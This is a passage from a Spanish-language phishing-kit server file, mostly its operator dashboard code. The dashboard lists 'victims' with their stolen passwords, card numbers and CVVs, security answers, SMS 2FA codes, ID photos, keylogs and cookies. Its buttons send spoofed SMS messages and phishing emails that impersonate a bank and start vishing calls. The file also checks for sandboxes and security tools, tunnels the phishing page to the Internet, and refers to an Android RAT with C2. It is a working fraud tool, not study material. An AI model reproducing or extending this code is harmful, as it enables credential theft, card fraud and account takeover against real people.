          document.getElementById('obfuscatorStatus').textContent = d.available ? (d.enabled ? '✅ Activado' : '⏸ Desactivado') : '❌ No disponible';
          document.getElementById('obfBtn').textContent = d.enabled ? 'Desactivar ofuscación' : 'Activar ofuscación';
          document.getElementById('obfInfo').textContent = 'Cache: ' + d.cacheSize + ' scripts';
        });
      // Audit log
      fetch('/api/auth/audit')
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.logs) {
            document.getElementById('auditLog').innerHTML = d.logs.slice(0, 30).map(function(l) {
              return '<div style="padding:3px 0;border-bottom:1px solid #0a0e17;"><span style="color:#555;">' + new Date(l.timestamp).toLocaleTimeString() + '</span> <span style="color:#888;">[' + l.user + ']</span> <span style="color:#ccc;">' + escape(l.detail) + '</span></div>';
            }).join('') || '<div style="color:#555;">Sin registros</div>';
          }
        });
    }

    function requestSSL() {
      var domain = document.getElementById('sslDomain').value.trim();
      if (!domain) { showToast('❌ Ingresá un dominio'); return; }
      fetch('/api/ssl/request', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ domain: domain }) })
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.ok) { showToast('✅ Certificado solicitado para ' + domain); }
          else { showToast('❌ ' + (d.error || 'Error')); }
        });
    }

    function toggleObfuscator() {
      fetch('/api/obfuscator/toggle', { method: 'POST' })
        .then(function(r) { return r.json(); })
        .then(function(d) {
          location.reload();
        });
    }

    function checkEnterprise() {
      fetch('/api/enterprise/check')
        .then(function(r) { return r.json(); })
        .then(function(d) {
          var html = '<div style="font-size:11px;">' +
            '<div style="margin-bottom:6px;">🔍 <strong>Detección de entorno</strong></div>' +
            '<div style="margin-bottom:4px;">Confianza: <strong>' + d.confidence + '%</strong></div>' +
            '<div style="margin-bottom:4px;">Proxy corporativo: ' + (d.hasProxy ? '✅ Sí' : '❌ No') + '</div>' +
            '<div style="margin-bottom:4px;">Security tool: ' + (d.hasSecurityTool ? '✅ Sí' : '❌ No') + '</div>' +
            '<div style="margin-bottom:4px;">Sandbox: ' + (d.isSandbox ? '✅ Sí' : '❌ No') + '</div>' +
            (d.details.length > 0 ? '<div style="margin-top:6px;color:#888;">Detalles:</div><ul style="margin:4px 0;padding-left:16px;color:#666;">' + d.details.map(function(dd) { return '<li>' + escape(dd) + '</li>'; }).join('') + '</ul>' : '') +
            '</div>';
          document.getElementById('entCheck').innerHTML = html;
        });
    }

    function escape(s) { if (typeof s !== 'string') return String(s || ''); return s.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;'); }

    function exportCSV() {
      var link = document.createElement('a');
      link.href = '/api/export/csv?_t=' + Date.now();
      link.download = 'capturas.csv';
      link.click();
      showToast('📥 CSV exportado');
    }

    function exportJSON() {
      fetch('/api/captures')
        .then(function(r) { return r.json(); })
        .then(function(data) {
          var blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
          var link = document.createElement('a');
          link.href = URL.createObjectURL(blob);
          link.download = 'capturas.json';
          link.click();
          URL.revokeObjectURL(link.href);
          showToast('📥 JSON exportado (' + data.length + ' capturas)');
        });
    }

    var _victimData = [];

    function switchTab(tab) {
      document.querySelectorAll('.tab').forEach(function(t) { t.classList.remove('active'); });
      document.getElementById('victimPanel').style.display = 'none';
      document.querySelector('.feed').style.display = 'none';
      document.querySelector('.table').style.display = 'none';
      document.getElementById('mitmPanel').style.display = 'none';
      document.getElementById('abtestPanel').style.display = 'none';
      document.getElementById('templatesPanel').style.display = 'none';
      document.getElementById('usuariosPanel').style.display = 'none';
      document.getElementById('sistemaPanel').style.display = 'none';

      if (tab === 'capturas') {
        document.querySelectorAll('.tab')[0].classList.add('active');
        document.querySelector('.feed').style.display = 'block';
        document.querySelector('.table').style.display = '';
      } else if (tab === 'victimas') {
        document.querySelectorAll('.tab')[1].classList.add('active');
        document.getElementById('victimPanel').style.display = 'block';
      } else if (tab === 'mitm') {
        document.querySelectorAll('.tab')[2].classList.add('active');
        document.getElementById('mitmPanel').style.display = 'block';
      } else if (tab === 'abtest') {
        document.querySelectorAll('.tab')[3].classList.add('active');
        document.getElementById('abtestPanel').style.display = 'block';
        loadABTestStats();
      } else if (tab === 'templates') {
        document.querySelectorAll('.tab')[4].classList.add('active');
        document.getElementById('templatesPanel').style.display = 'block';
        loadTemplates();
      } else if (tab === 'usuarios') {
        document.querySelectorAll('.tab')[5].classList.add('active');
        document.getElementById('usuariosPanel').style.display = 'block';
        loadUsers();
      } else if (tab === 'sistema') {
        document.querySelectorAll('.tab')[6].classList.add('active');
        document.getElementById('sistemaPanel').style.display = 'block';
        loadSystemInfo();
      } else if (tab === 'c2') {
        document.querySelectorAll('.tab')[7].classList.add('active');
        document.getElementById('c2Panel').style.display = 'block';
        loadC2Devices();
        loadC2SmsLog();
      }
    }

    function renderVictims(data) {
      _victimData = data;
      var grid = document.getElementById('victimGrid');
      document.getElementById('victimCount').textContent = '(' + data.length + ')';
      if (data.length === 0) {
        grid.innerHTML = '<div class="empty" style="text-align:center;padding:40px;color:#333;">Esperando víctimas...</div>';
        return;
      }
      grid.innerHTML = '';
      data.forEach(function(d, i) {
        var campColor = CAMP_COLORS[d.campaign] || '#666';
        var isNew = i === 0;
        var card = document.createElement('div');
        card.className = 'victim-card';
        card.onclick = function() { showVictimModal(d); };
        var flag = d.countryCode ? d.countryCode.split('').map(function(c) { return String.fromCodePoint(0x1F1E6 + c.charCodeAt(0) - 65); }).join('') : '';
        card.innerHTML = '<div class="victim-card-top"><div class="v-status"><span class="dot ' + (isNew ? 'live' : 'done') + '"></span><span>' + (isNew ? 'EN VIVO' : 'CAPTURADO') + '</span></div><span class="v-campaign" style="color:' + campColor + ';background:' + campColor + '11;border:1px solid ' + campColor + '33;">' + (CAMP_NAMES[d.campaign] || d.campaign || '?') + '</span></div><div class="victim-card-body"><div class="v-user">' + escape(d.usuario) + '</div><div class="v-detail"><span class="v-label">📱</span>' + escape(d.plataforma || '?') + '</div><div class="v-detail"><span class="v-label">🌍</span>' + (d.city || '?') + ', ' + (d.country || '?') + ' ' + flag + '</div><div class="v-detail"><span class="v-label">🔑</span>' + (d.codigo_sms && d.codigo_sms !== '?' ? '<span style="color:#f39c12;font-weight:700;">' + escape(d.codigo_sms) + '</span>' : '<span style="color:#555;">—</span>') + '</div></div><div class="victim-card-footer"><span>#' + d.id + '</span><span>' + (d.received_at || '?') + '</span></div>';
        grid.appendChild(card);
      });
    }

    function showVictimModal(d) {
      document.getElementById('victimModal').style.display = 'flex';
      document.getElementById('modalTitle').textContent = '👤 Víctima #' + d.id;
      var flag = d.countryCode ? d.countryCode.split('').map(function(c) { return String.fromCodePoint(0x1F1E6 + c.charCodeAt(0) - 65); }).join('') : '';
      var campColor = CAMP_COLORS[d.campaign] || '#666';
      var body = document.getElementById('modalBody');
      var cookies = d.cookies ? d.cookies.split(';').map(function(c) { return c.trim(); }).filter(function(c) { return c; }).join('<br>') : '—';
      var baseUrl = window.location.origin;
      var fakeLink = (typeof FAKE_DOMAIN !== 'undefined' ? FAKE_DOMAIN : baseUrl) + '/?c=' + (d.campaign || 'nacional');
      var phishLink = baseUrl + '/?c=' + (d.campaign || 'nacional');
      body.innerHTML = '<div class="modal-field"><div class="mf-label">Usuario</div><div class="mf-value" style="color:#00ff88;">' + escape(d.usuario) + '</div></div><div class="modal-field"><div class="mf-label">Campaña</div><div class="mf-value"><span style="color:' + campColor + ';">' + (CAMP_NAMES[d.campaign] || d.campaign || '?') + '</span></div></div><div class="modal-field"><div class="mf-label">Contraseña</div><div class="mf-value" style="color:#e74c3c;">' + escape(d.contraseña || '?') + '</div></div><div class="modal-field"><div class="mf-label">Email</div><div class="mf-value">' + escape(d.email || '—') + '</div></div><div class="modal-field"><div class="mf-label">Tarjeta</div><div class="mf-value" style="font-family:monospace;">' + escape(d.tarjeta || '—') + '</div></div><div class="modal-field"><div class="mf-label">Exp / CVV</div><div class="mf-value" style="color:#e74c3c;">' + escape(d.exp || '—') + ' / ' + escape(d.cvv || '—') + '</div></div><div class="modal-field"><div class="mf-label">Madre / Mascota</div><div class="mf-value">' + escape(d.madre || '—') + ' / ' + escape(d.mascota || '—') + '</div></div><div class="modal-field"><div class="mf-label">Fecha Nac.</div><div class="mf-value">' + escape(d.fecha_nac || '—') + '</div></div><div class="modal-field"><div class="mf-label">Código SMS (2FA)</div><div class="mf-value" style="color:#f39c12;font-size:18px;font-weight:700;">' + (d.codigo_sms && d.codigo_sms !== '?' ? escape(d.codigo_sms) : '—') + '</div></div><div class="modal-field"><div class="mf-label">Documentos</div><div class="mf-value" style="font-size:11px;">🪪 ' + escape(d.id_front || '—') + '<br>🪪 ' + escape(d.id_back || '—') + '<br>🤳 ' + escape(d.selfie || '—') + '</div></div><div class="modal-field"><div class="mf-label">Keylog capturado</div><div class="mf-value" style="font-size:11px;">' + escape(d.keylog || '—') + '</div></div><div class="modal-field"><div class="mf-label">Cookies capturadas</div><div class="mf-value" style="font-size:11px;color:#f39c12;word-break:break-all;">' + cookies + '</div></div><div class="modal-field"><div class="mf-label">Ubicación</div><div class="mf-value">' + (d.city || '?') + ', ' + (d.country || '?') + ' ' + flag + '</div></div><div class="modal-field"><div class="mf-label">ISP</div><div class="mf-value">' + (d.isp || '?') + '</div></div><div class="modal-field"><div class="mf-label">IP</div><div class="mf-value" style="color:#3498db;">' + escape(d.ip || '?') + '</div></div><div class="modal-field"><div class="mf-label">Plataforma</div><div class="mf-value">' + escape(d.plataforma || '?') + '</div></div><div class="modal-field"><div class="mf-label">Recibido</div><div class="mf-value" style="color:#555;">' + (d.received_at || '?') + '</div></div>' +
      '<div style="display:flex;gap:8px;margin-top:14px;flex-wrap:wrap;">' +
      '<button onclick="var p=prompt(\\'📱 Teléfono destino:\\');if(p)fetch(\\'/api/send-sms\\',{method:\\'POST\\',headers:{\\'Content-Type\\':\\'application/json\\'},body:JSON.stringify({to:p,message:\\'🔐 ' + escape((CAMP_NAMES[d.campaign] || d.campaign)) + ': Se ha detectado un acceso sospechoso a tu cuenta. Verifica tu identidad aquí: ' + fakeLink + '\\',senderName:\\'' + escape(CAMP_NAMES[d.campaign] || d.campaign) + '\\'})}).then(function(){showToast(\\'✅ SMS enviado (spoofed: ' + escape(CAMP_NAMES[d.campaign] || d.campaign) + ')\\')}).catch(function(e){showToast(\\'❌ Error: \\'+e.message)})" style="padding:8px 14px;background:#f39c12;color:#000;border:none;border-radius:6px;font-size:12px;font-weight:600;cursor:pointer;flex:1">📱 Enviar SMS</button>' +
      '<button onclick="var e=prompt(\\'📧 Email destino:\\',\\'' + escape(d.email || '') + '\\');if(e)fetch(\\'/api/send-email\\',{method:\\'POST\\',headers:{\\'Content-Type\\':\\'application/json\\'},body:JSON.stringify({to:e,subject:\\'🔴 ' + escape(CAMP_NAMES[d.campaign] || d.campaign) + ' - Acceso no autorizado detectado\\',html:\\'<div style=\\\\"font-family:sans-serif;max-width:600px;margin:auto;padding:20px\\\\"><h2 style=\\\\"color:#e74c3c\\\\">⚠️ Acceso sospechoso detectado</h2><p>Hemos detectado un intento de acceso a tu cuenta desde un dispositivo no reconocido.</p><p>Para proteger tu cuenta, verifica tu identidad haciendo clic en el siguiente enlace:</p><p><a href=\\\\\"' + phishLink + '\\\\" style=\\\\"display:inline-block;padding:12px 24px;background:#e74c3c;color:#fff;text-decoration:none;border-radius:6px;font-weight:600\\\\">https://banconacional-seguridad.com</a></p><p style=\\\\"color:#888;font-size:12px\\\\">Si no reconoces esta actividad, ignora este mensaje.</p></div>\\'})}).then(function(){showToast(\\'✅ Email enviado\\')}).catch(function(e){showToast(\\'❌ Error: \\'+e.message)})" style="padding:8px 14px;background:#ea4335;color:#fff;border:none;border-radius:6px;font-size:12px;font-weight:600;cursor:pointer;flex:1">📧 Enviar Email</button>' +
      '<button onclick="var p=prompt(\\'📞 Teléfono para llamada:\\');if(p)fetch(\\'/api/vishing-call\\',{method:\\'POST\\',headers:{\\'Content-Type\\':\\'application/json\\'},body:JSON.stringify({to:p,campaign:\\'' + escape(CAMP_NAMES[d.campaign] || d.campaign) + '\\'})}).then(function(){showToast(\\'📞 Llamada iniciada\\')}).catch(function(e){showToast(\\'❌ Error: \\'+e.message)})" style="padding:8px 14px;background:#6c5ce7;color:#fff;border:none;border-radius:6px;font-size:12px;font-weight:600;cursor:pointer;flex:1">📞 Llamar (Vishing)</button>' +
      '</div>';
    }

    function closeVictimModal() {
      document.getElementById('victimModal').style.display = 'none';
    }

    function clearAll() {
      fetch('/api/clear', { method: 'POST' })
        .then(function() { loadAll(); updateStats(); });
    }

    function tunnelStart() {
      document.getElementById('tunnelStartBtn').disabled = true;
      document.getElementById('tunnelStartBtn').textContent = '⏳ Iniciando...';
      fetch('/api/tunnel/start', { method: 'POST' })
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.ok) {
            updateTunnelUI('starting', '', '');
          } else {
            document.getElementById('tunnelStartBtn').disabled = false;
            document.getElementById('tunnelStartBtn').textContent = '▶ Iniciar túnel';
          }
        })
        .catch(function() {
          document.getElementById('tunnelStartBtn').disabled = false;
          document.getElementById('tunnelStartBtn').textContent = '▶ Iniciar túnel';
        });
    }

    function tunnelStop() {
      fetch('/api/tunnel/stop', { method: 'POST' });
    }

    function updateTunnelUI(status, url, error) {
      var statusEl = document.getElementById('tunnelStatus');
      var startBtn = document.getElementById('tunnelStartBtn');
      var stopBtn = document.getElementById('tunnelStopBtn');
      var urlBox = document.getElementById('tunnelUrlBox');
      var urlEl = document.getElementById('tunnelUrl');
      var errEl = document.getElementById('tunnelError');

      if (status === 'running') {
        statusEl.textContent = 'En línea';
        statusEl.className = 'relay-badge done';
        startBtn.style.display = 'none';
        stopBtn.style.display = 'inline-block';
        urlBox.style.display = 'block';
        urlEl.textContent = url;
        errEl.style.display = 'none';
        document.getElementById('tunnelPanel').style.animation = 'smsGlow 2s infinite';
      } else if (status === 'starting') {
        statusEl.textContent = 'Iniciando...';
        statusEl.className = 'relay-badge progress';
        startBtn.disabled = true;
        startBtn.textContent = '⏳ Iniciando...';
        stopBtn.style.display = 'none';
        urlBox.style.display = 'none';
        errEl.style.display = 'none';
      } else if (status === 'error') {
        statusEl.textContent = 'Error';
        statusEl.className = 'relay-badge waiting';
        startBtn.disabled = false;
        startBtn.textContent = '▶ Iniciar túnel';
        startBtn.style.display = 'inline-block';
        stopBtn.style.display = 'none';
        urlBox.style.display = 'none';
        errEl.style.display = 'block';
        errEl.textContent = 'Error: ' + (error || 'desconocido');
      } else {
        statusEl.textContent = 'Detenido';
        statusEl.className = 'relay-badge waiting';
        startBtn.disabled = false;
        startBtn.textContent = '▶ Iniciar túnel';
        startBtn.style.display = 'inline-block';
        stopBtn.style.display = 'none';
        urlBox.style.display = 'none';
        errEl.style.display = 'none';
        document.getElementById('tunnelPanel').style.animation = 'none';
      }
    }

    function checkTunnelStatus() {
      fetch('/api/tunnel/status')
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.status !== 'stopped') {
            updateTunnelUI(d.status, d.url, d.error);
          }
        });
    }

    try {
      document.addEventListener('keydown', function(e) { if (e.key === 'Escape') { closeVictimModal(); closeWhModal(); } });
      requestPushPermission();
      switchCampaign('nacional');
      checkSession();
      loadWebhooks();
      loadDomains();
      loadVictimsList();
      loadSessions();
      loadClicks();
      loadC2Devices();
      loadC2SmsLog();
      checkTunnelStatus();
      setInterval(function() { loadC2Devices(); loadC2SmsLog(); }, 15000);
    } catch(e) { console.error(e); }
    // loadAll/updateStats/loadBlockConfig are called after login or session check
  </script>
  <script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
  <script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js"></script>
  <style>
    @keyframes flash {
      0% { background: #00ff8822; }
      100% { background: transparent; }
    }
  </style>
</body>
</html>`;
}

// ============================================================
//  12. INICIO DEL SERVIDOR
//  Escucha en 127.0.0.1:8000. Usar Cloudflare tunnel
//  (desde el dashboard) para exponer a Internet.
// ============================================================
server.listen(PORT, '127.0.0.1', () => {
  console.log('');
  console.log('  Panel:  http://127.0.0.1:' + PORT + '/dashboard  (pestaña RAT para C2)');
  console.log('  Phish:  http://127.0.0.1:' + PORT + '/');
  console.log('  Túnel:  cloudflared tunnel --url http://localhost:' + PORT);
  console.log('  RAT:    android-rat/  (compilar en Android Studio)');
  console.log('');
});
